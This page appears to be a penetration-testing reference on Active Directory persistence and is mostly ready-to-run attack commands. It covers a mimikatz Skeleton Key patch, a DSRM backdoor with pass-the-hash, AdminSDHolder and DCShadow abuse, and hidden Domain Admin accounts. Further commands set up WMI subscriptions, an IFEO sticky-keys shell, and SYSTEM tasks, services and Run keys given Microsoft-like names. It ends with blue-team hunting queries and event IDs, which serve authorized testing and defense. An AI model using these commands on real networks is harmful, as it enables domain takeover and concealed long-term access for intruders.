# Active Directory Persistence

Persistence mechanisms should only be deployed when explicitly authorized in an engagement scope, documented thoroughly, and removed during cleanup (see [Persistence Overview](../persistence/README.md)).

---

## 1. Persistence Tiers & Cross-References

| Tier | Durability | Techniques | Canonical Page |
|---|---|---|---|
| **Tier 0** | Survives user resets, account deletion & `krbtgt` rotation (except CA rebuild / double `krbtgt` reset) | Golden Ticket, Forged CA Cert (`DPERSIST1`), Golden SAML | [Kerberos Ticket Attacks](kerberos-tickets.md), [ADCS Relay & CA](adcs-relay-and-ca.md), [AD FS Attacks](adfs.md) |
| **Tier 1** | Survives password resets & account lockouts | Shadow Credentials, ADCS User Certs, `AdminSDHolder`, DCSync ACL, `sIDHistory`, DSRM Backdoor, Diamond/Sapphire Tickets, RBCD | [AD ACL Abuse](ad-acl-abuse.md), [SID History Abuse](sid-history.md), [RBCD](delegation-rbcd.md), [Kerberos Ticket Attacks](kerberos-tickets.md) |
| **Tier 2** | Survives reboots & routine cleanups | `DCShadow`, GPO Scheduled Tasks, Nested Group / ACL Backdoors, WMI Event Subscriptions, Skeleton Key (in-memory only) | [GPO Abuse](gpo-abuse.md), [AD ACL Abuse](ad-acl-abuse.md) |
| **Tier 3** | Host-level persistence | Scheduled Tasks, Registry Run / `Userinit` / IFEO Sticky Keys, Windows Services, SSH Keys | [Remote Management](../lateral/remote-management.md) |

---

## 2. Directory & Domain Controller Persistence Techniques

### Skeleton Key (In-Memory LSASS Patch — Does Not Survive Reboot)

Patches LSASS on a DC so any domain account accepts either its real password or `mimikatz`:

```cmd
mimikatz.exe "privilege::debug" "misc::skeleton" exit
net use \\<DC_FQDN>\IPC$ /user:<NETBIOS>\<USERNAME> mimikatz
```

### DSRM Backdoor (Local DC Admin Outside AD)

Directory Services Restore Mode (`DSRM`) is a local admin account on every DC unaffected by domain password resets:

```cmd
:: 1. Dump existing DSRM hash or reset DSRM password via ntdsutil
mimikatz.exe "token::elevate" "lsadump::sam" exit
ntdsutil "set DSRM password" "reset password on server <DC_NAME>" "<NEW_PASSWORD>" quit quit

:: 2. Allow network DSRM logon (2 = always; 1 = only when AD services stopped)
reg add "HKLM\System\CurrentControlSet\Control\Lsa" /v DsrmAdminLogonBehavior /t REG_DWORD /d 2 /f
```

```bash
# 3. Authenticate remotely via Pass-the-Hash using the DSRM NT hash
impacket-secretsdump 'Administrator@<DC_IP>' -hashes ':<DSRM_NT_HASH>'
```

### `AdminSDHolder` Abuse (Self-Healing Every 60 Minutes)

The `SDProp` process runs every 60 minutes on the PDC Emulator and copies the `CN=AdminSDHolder,CN=System` ACL onto all protected privileged accounts (`adminCount=1`):

```powershell
# Grant GenericAll on AdminSDHolder and trigger SDProp immediately
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=<DOMAIN>,DC=<TLD>' -PrincipalIdentity '<USERNAME>' -Rights All -Verbose
Invoke-ADSDPropagation
$rootDSE = [ADSI]'LDAP://RootDSE'
$rootDSE.Put('fixupInheritance', 1)
$rootDSE.SetInfo()
```

### `DCShadow` (Rogue DC Replication Push)

Registers an attacker workstation as a temporary Domain Controller via RPC and pushes attribute changes (`sIDHistory`, `primaryGroupID`, `userAccountControl`, `servicePrincipalName`) as DC-to-DC replication, bypassing normal LDAP write auditing (`4738`):

```cmd
:: Terminal 1 (DA context): stage attribute push
mimikatz.exe "lsadump::dcshadow /object:<TARGET_USER> /attribute:sidhistory /value:<DOMAIN_SID>-512"

:: Terminal 2: trigger replication push
mimikatz.exe "lsadump::dcshadow /push"
```

### Nested Group, Machine Account & ACL Backdoors

```powershell
# Nested hidden group membership
New-ADGroup -Name 'IT-Infrastructure-Team' -GroupScope Global
Add-ADGroupMember -Identity 'IT-Infrastructure-Team' -Members '<USERNAME>'
Add-ADGroupMember -Identity 'Domain Admins' -Members 'IT-Infrastructure-Team'

# High-value alternative groups: Account Operators, Backup Operators, DnsAdmins, Schema Admins, Group Policy Creator Owners
# Blend-in user or machine account ($ accounts are frequently overlooked in user audits)
New-ADUser -Name 'svc-backup-agent' -SamAccountName 'svc-backup-agent' -AccountPassword (ConvertTo-SecureString '<PASSWORD>' -AsPlainText -Force) -PasswordNeverExpires $true -Enabled $true
Add-ADGroupMember -Identity 'Domain Admins' -Members 'svc-backup-agent'
```

```bash
impacket-addcomputer '<DOMAIN>/<USERNAME>:<PASSWORD>' -computer-name '<FAKE_COMPUTER>$' -computer-pass '<PASSWORD>'
```

---

## 3. Host-Level Persistence (WMI, Tasks, Registry, Services)

### WMI Event Subscription (`root\subscription`)

```powershell
$Filter = Set-WmiInstance -Namespace 'root\subscription' -Class __EventFilter -Arguments @{
    Name = '<FILTER_NAME>'; EventNamespace = 'root\cimv2'; QueryLanguage = 'WQL'
    Query = "SELECT * FROM __InstanceCreationEvent WITHIN 15 WHERE TargetInstance ISA 'Win32_LogonSession' AND TargetInstance.LogonType = 2"
}
$Consumer = Set-WmiInstance -Namespace 'root\subscription' -Class CommandLineEventConsumer -Arguments @{
    Name = '<CONSUMER_NAME>'; CommandLineTemplate = '<PAYLOAD_PATH>'
}
Set-WmiInstance -Namespace 'root\subscription' -Class __FilterToConsumerBinding -Arguments @{
    Filter = $Filter; Consumer = $Consumer
}

# Cleanup
Get-WmiObject -Namespace 'root\subscription' -Class __EventFilter | Where-Object { $_.Name -eq '<FILTER_NAME>' } | Remove-WmiObject
```

### Scheduled Tasks, Registry & Services

```cmd
:: Scheduled task (SYSTEM on boot)
schtasks /create /tn "Microsoft\Windows\WindowsUpdate\UpdateHelper" /tr "<PAYLOAD_PATH>" /sc onstart /ru SYSTEM /f

:: Registry Run key, Userinit hijack (keep trailing comma), and IFEO Sticky Keys (sethc.exe / utilman.exe / osk.exe / narrator.exe / magnify.exe)
reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" /v "MicrosoftSecurityUpdate" /t REG_SZ /d "<PAYLOAD_PATH>" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v "Userinit" /t REG_SZ /d "C:\Windows\system32\userinit.exe,<PAYLOAD_PATH>," /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f

:: Windows Service (check weak permissions first with SharpUp / accesschk)
SharpUp.exe audit
accesschk.exe -uwcqv "Authenticated Users" *
sc create "WindowsTelemetryService" binpath= "<PAYLOAD_PATH>" start= auto displayname= "Windows Telemetry" type= own
sc start "WindowsTelemetryService"
```

```powershell
# Hidden scheduled task (-Hidden)
$Action = New-ScheduledTaskAction -Execute '<PAYLOAD_PATH>'
$Trigger = New-ScheduledTaskTrigger -AtStartup
$Settings = New-ScheduledTaskSettingsSet -Hidden
$Principal = New-ScheduledTaskPrincipal -UserID 'NT AUTHORITY\SYSTEM' -RunLevel Highest
Register-ScheduledTask -TaskName 'Microsoft\Windows\Maintenance\WinSAT' -Action $Action -Trigger $Trigger -Settings $Settings -Principal $Principal -Force
```

```bash
# Remote service via Impacket
impacket-services '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_IP>' create -name 'WinUpdate' -display 'Windows Update Service' -path '<PAYLOAD_PATH>'
impacket-services '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_IP>' start -name 'WinUpdate'
```

---

## 4. Recovery Survival Matrix & Blue Team Verification

| Defense Action | Golden Ticket | Forged CA (`DPERSIST1`) | Shadow Creds | DCSync ACL | `AdminSDHolder` | DSRM | GPO Task | WMI Sub |
|---|---|---|---|---|---|---|---|---|
| User password reset | Survives | Survives | Survives | Survives | Survives | Survives | Survives | Survives |
| `krbtgt` reset (x2) | **Defeated** | Survives | Survives | Survives | Survives | Survives | Survives | Survives |
| Backdoor acct deleted | Survives | Survives | **Defeated** | **Defeated** | **Defeated** | Survives | Survives | Survives |
| DC reboot | Survives | Survives | Survives | Survives | Survives | Survives | Survives | Survives |
| CA infrastructure rebuilt | Survives | **Defeated** | Survives | Survives | Survives | Survives | Survives | Survives |

### Verification & Hunting Queries (Blue Team / Cleanup Audit)

```powershell
Get-ADGroupMember 'Domain Admins' | Select-Object Name, DistinguishedName
Get-ADUser -Filter * -Properties SIDHistory | Where-Object { $_.SIDHistory -ne $null } | Select-Object Name, SIDHistory
Get-DomainObjectAcl 'CN=AdminSDHolder,CN=System,DC=<DOMAIN>,DC=<TLD>' -ResolveGUIDs | Where-Object { $_.ActiveDirectoryRights -match 'GenericAll|WriteDacl|GenericWrite' }
Get-DomainObjectAcl 'DC=<DOMAIN>,DC=<TLD>' -ResolveGUIDs | Where-Object { $_.ObjectAceType -match 'DS-Replication' } | Select-Object SecurityIdentifier, ObjectAceType
Get-ADUser -Filter * -Properties 'msDS-KeyCredentialLink' | Where-Object { $_.'msDS-KeyCredentialLink' -ne $null } | Select-Object Name
Get-WmiObject -Namespace 'root\subscription' -Class __FilterToConsumerBinding   # Or Get-WMIPersistence.ps1
Get-WmiObject Win32_Service | Where-Object { $_.PathName -notmatch 'system32|SysWOW64|Program Files' } | Select-Object Name, PathName, StartMode
```

```cmd
reg query "HKLM\System\CurrentControlSet\Control\Lsa" /v DsrmAdminLogonBehavior
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options" /s | findstr "Debugger"
```

### Key Event IDs & MITRE ATT&CK

- **Event IDs:** `4624` (logon anomalies / non-existent users), `4768`/`4769`/`4770` (Kerberos TGT / TGS / ticket renewal), `4794` (DSRM password set), `4657` (`DsrmAdminLogonBehavior` reg mod), `4928`/`4929` (`DCShadow` replica source added/removed), `5136`/`5137`/`5141` (AD object modified/created/deleted), `4765`/`4766` (SID History), `4886`/`4887` (ADCS certs), `4670`/`4662` (`AdminSDHolder`/DCSync ACL), `5859`–`5861` (WMI subscription), `7045` (new service), `4698` (scheduled task).
- **MITRE ATT&CK:** `T1558.001` (Ticket forgery), `T1207` (`DCShadow`), `T1134.005` (`SIDHistory`), `T1098.001` (Shadow Creds), `T1484.001` (GPO), `T1546.003` (WMI), `T1053.005` (Scheduled Task), `T1543.003` (Service), `T1547.001` (Run Keys), `T1546.012` (IFEO), `T1003.006` (DCSync), `T1649` (ADCS), `T1606.002` (Golden SAML), `T1136.002` (Domain Account).
